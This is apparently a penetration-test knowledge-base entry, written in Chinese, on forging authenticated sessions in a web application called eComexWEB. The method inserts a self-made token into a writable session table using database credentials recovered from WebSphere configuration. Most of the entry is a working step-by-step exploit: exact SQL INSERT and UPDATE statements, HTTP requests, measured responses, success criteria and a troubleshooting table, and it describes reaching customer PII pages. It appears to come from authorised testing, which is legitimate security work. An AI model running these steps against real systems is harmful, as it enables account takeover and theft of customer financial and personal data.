# eComexWEB：会话令牌表可写 → DB 层伪造任意 cliente 的已认证 Web 会话

> 定位：与 kb 1076（login.action 只校验格式就签发会话）、kb 1080（任意 Nro Cliente 取数面）、
> kb 1321（数据源账号对 cemaesol 有 UPDATE+INSERT）并列的第四条独立路径。
> 前三条都在 HTTP 层/业务表层，本条是**令牌存储本身可写**：不登录、不猜号，直接造一张会话凭证。

## 0. 攻击链位置

```
数据源凭据（WebSphere resources.xml {xor} → 明文）        [kb 1087/1089]
  └─ SQL 通道（本例：落地主机 VBS 取数器 → SQLOLEDB → <DB_HOST>:1433/comex）
       └─ 【本条】INSERT dbo.ceisoltokens（自造 64 位 token + 任意 cliente）
            └─ GET /eComexWEB/bandejaAprobacion.action?token=<自造> → 已认证会话
                 └─ JSESSIONID 复用 → consultaSolicitudes / cargaFormulario（客户 PII）
```

## 1. 前置条件

1. **comex 库数据源账号口令**，或任意能对该库执行 SQL 的通道。本例来源是同机 WebSphere
   profile 的 `resources.xml`（`{xor}` 可逆混淆），账号记为 `<DB_USER>` / `<REDACTED>`。
2. 目标 Web 入口 `https://<HOST>/eComexWEB/` 公网可达（公网直达 + 内网 SQL 的组合即可）。
3. SQL 执行通道若经 cmd/中间件转发：SQL 写成**一行**、不用双引号、先 `SET NOCOUNT ON`。
4. 发 HTTP 时 **必须** `curl -sk --noproxy '*'`（Python `requests.Session().trust_env=False`）。
   本类目标最常见误判就是代理页伪造的 200/404。

## 2. 为什么可行：会话校验是纯 DB 查表

`dbo.ceisoltokens` 就是会话白名单本体：

| 列 | 含义 | 备注 |
|---|---|---|
| `idtoken` | 自增主键 | 中和回滚时用它定位 |
| `token` | 64 位字母数字随机串 | **无签名、无校验位、无派生** |
| `cuit` / `cuil` | 身份标识 | 不与 token 做绑定校验 |
| `cliente` | 归属客户号 | 决定伪造出来的会话身份 |
| `fechoratoken` | 签发时间 | 只用于展示/清理 |
| `[expirado ]` | 失效位 | **注意列名带空格**，必须写 `[expirado ]` |

服务端收到 `?token=` 后只做「表里有没有这一行 + expirado=0」，命中就建 `JSESSIONID` 会话，
不校验 IP/UA/来源、不在内存里维护状态、不产生任何登录/审计事件。
因此 **谁能写这张表，谁就能造会话**。

实测权限矩阵（数据源账号 `<DB_USER>`，自述只读、`IS_MEMBER('db_datareader')=1`、非 db_datawriter）：

```
HAS_PERMS_BY_NAME('dbo.ceisoltokens','OBJECT','INSERT') = 1
HAS_PERMS_BY_NAME('dbo.ceisoltokens','OBJECT','UPDATE') = 1
HAS_PERMS_BY_NAME('dbo.ceisoltokens','OBJECT','DELETE') = 0   ← DELETE 实测 229
HAS_PERMS_BY_NAME('dbo.ceisoltokens','OBJECT','SELECT') = 1
```

## 3. 第 1 步：认表（只读）

```sql
SET NOCOUNT ON;
SELECT TOP 3 idtoken, LEN(token) AS tl, cliente, fechoratoken, [expirado ]
FROM dbo.ceisoltokens WHERE cliente=<CLIENTE> ORDER BY idtoken DESC;
```

实测回显：

```
idtoken   tl  cliente  fechoratoken            expirado
5077791   64  1009     2026-11-12 18:05:41.000  0
```

判读：token 长度恒为 64、`expirado` 只有 0/1 两态 → 就是一个裸白名单表。
基线总量（用于自检只增一行）：`SELECT COUNT(*), MAX(idtoken) FROM dbo.ceisoltokens` → `5042491 / 5077794`。

## 4. 第 2 步：INSERT 自造令牌（唯一写操作）

```sql
INSERT INTO dbo.ceisoltokens (token, cuit, cuil, cliente, fechoratoken, [expirado ])
OUTPUT inserted.idtoken, inserted.token, inserted.cliente, inserted.fechoratoken, inserted.[expirado ]
VALUES ('<64位随机字母数字>', <11位cuit>, <11位cuil>, <CLIENTE>, GETDATE(), 0);
```

实测回显：

```
5077796 | bAof...（64位）| 1009 | 2026-11-12 18:12:46 | 0
```

要点：`cuit/cuil` 不做校验位与归属校验（任填 11 位即可）；`cliente` 就是你将要变成的身份。
记下 `idtoken`（本例 5077796），回滚只能靠它。

## 5. 第 3 步：用 token 换会话（无任何 Cookie）

```http
GET /eComexWEB/bandejaAprobacion.action?token=<64位自造token> HTTP/1.1
Host: <HOST>
```

实测：

```
HTTP/1.1 200 OK
Set-Cookie: JSESSIONID=0000ZpL1mJO6w0HCPrG_rx6R0WN:-1; HttpOnly
size=2635
<title>Bandeja de Aprobacion</title>          ← 含 solicitudesForm、「Seleccione la solicitud para Aprobar」
```

阴性对照（必须一起做）：

```
GET /eComexWEB/bandejaAprobacion.action            （不带 token）
→ HTTP 200, size=33, <h1>Acceso No Autorizado</h1>
```

**判据**：自造 token = 200/≈2.6KB 正常托盘 + 下发 JSESSIONID；不可用 token = 200/33B。
两者同时成立，才算令牌被接受。注意两者 HTTP 状态码都是 200，**只能用 body 大小/标题区分**，
只看状态码会误判。

## 6. 第 4 步：证明这是真会话（只带 cookie，不带 token）

```
GET /eComexWEB/consultaSolicitudes.action                     Cookie: JSESSIONID=<上一步>
→ 200, size=5040           （匿名 → 33B）

GET /eComexWEB/cargaFormulario.action?numeroSolicitud=<ID>&usuario=<CLIENTE>
→ 200, size≈159200, <title>Carga de Formulario</title>   （匿名 → 33B）
```

页面返回真实业务数据：单据号、业务类型、状态、`importe`、`formulario_contacto`、
`formulario_email`、`formulario_telefono`、`benef_nombre`、`corresp_swift`（本库落盘时已脱敏为 `<PII>`）。
即：**无口令、无 OTP、无登录事件，拿到该 cliente 的完整数据面**。

## 7. 第 5 步：中和回滚（本表无 DELETE）

```
DELETE FROM dbo.ceisoltokens WHERE idtoken=<idtoken>;
→ EXEC_ERR: -2147217911 The DELETE permission was denied on the object 'ceisoltokens'
```

改用 UPDATE 把行废掉：

```sql
UPDATE dbo.ceisoltokens
SET token='ROLLBACK_<随机>', [expirado ]=1, fechoratoken='2000-01-01 00:00:00'
WHERE idtoken=<idtoken>;
```

实测 1 行更新；随后旧 token 与中性 token 复测均返回 200/33B → 失效确认。
**注意**：不中和就等于在生产库里留了一把永久后门钥匙（`expirado=0` 期间一直有效），
行本身删不掉，必须在报告里登记 idtoken 待清理。

## 8. 成立/证伪条件

成立（两处正向分叉都要有）：

- INSERT 返回新 idtoken，且该 token 访问 `bandejaAprobacion.action` 返回 ≈2.6KB 审批托盘 + `Set-Cookie: JSESSIONID`；
- 仅持该 cookie（不带 token）访问 `consultaSolicitudes.action` / `cargaFormulario.action` 返回业务页面（5KB / 150KB），而非 33B。

不成立（任一即证伪）：

- 自造 token 访问仍是 33B「Acceso No Autorizado」；
- 持其 JSESSIONID 访问业务 action 仍是 33B 未授权页（说明会话另有绑定/内存态校验）；
- INSERT 报 229（账号对该表无写权限，本条路径不适用）。

## 9. 失败排查速查

| 现象 | 常见原因 | 处理 |
|---|---|---|
| 一直 33B | token 截断/大小写错、`[expirado ]` 不为 0、cliente 无数据 | 回读该行 `SELECT token,[expirado ] FROM dbo.ceisoltokens WHERE idtoken=...` 校对 |
| 报 "Invalid column name 'expirado'" | 列名带空格 | 必须写 `[expirado ]`（含尾随空格） |
| 有响应但页面不像业务页 | F5 ASM 拦页 / 代理注入页 | `curl --noproxy '*'`，比对匿名 33B 基线 |
| INSERT 229 | 该账号无 INSERT | 换账号；或本条不适用 |
| DELETE 229 | 该表只授 INSERT/UPDATE | 用 UPDATE + `[expirado ]=1` 中和 |
| 200 但 body 为空 | 未跟 cookie / 请求被网关吞 | 显式 `-b 'JSESSIONID=...'`，看 `-D` 头里有无 Set-Cookie |
| 会话很快失效 | 有人跑了过期清理任务 | 复测前先 `SELECT [expirado ],fechoratoken` 确认行还在 |

## 10. 影响与边界

- **能力**：持 comex 数据源凭据者可在无凭据情况下伪造**任意** cliente 的 eComexWEB 会话，
  读取其审批托盘、单据列表与全表单 PII，绕过口令 + claveUnica/OTP 全链路。
- **本次实测范围**：写入/使用/中和的都是自造行（cliente 为合成伪会话身份），未触碰任何真实客户行；
  对真实审批人 cliente 的会话伪造未做（受「真实客户零改写」约束），但表结构上无任何区分。
- **合规表述**：写「该账号具备伪造任意会话的能力（已由自造行端到端证明）」，
  不要写「已接管真实客户账户」。
- 凭据、客户名、邮箱、电话、受益人一律 `<REDACTED>` / `<PII>` 落库。

## 11. 关联条目

- kb 1087 / 1089：WebSphere `resources.xml` → `{xor}` 口令还原 → 只读登录（凭据来源）。
- kb 1076：`login.action` 仅校验格式即签发已认证 JSESSIONID（HTTP 层另一条绕过）。
- kb 1080：格式登录后按任意 Nro Cliente 取数（本条的 HTTP 层对照面，同一批 action）。
- kb 1321：数据源账号对 `dbo.cemaesol`/`cemaesolaprob` 的对象级写权限（写业务数据）；
  本条写的是**会话表**，两者共同证明「只读账号」定性不成立。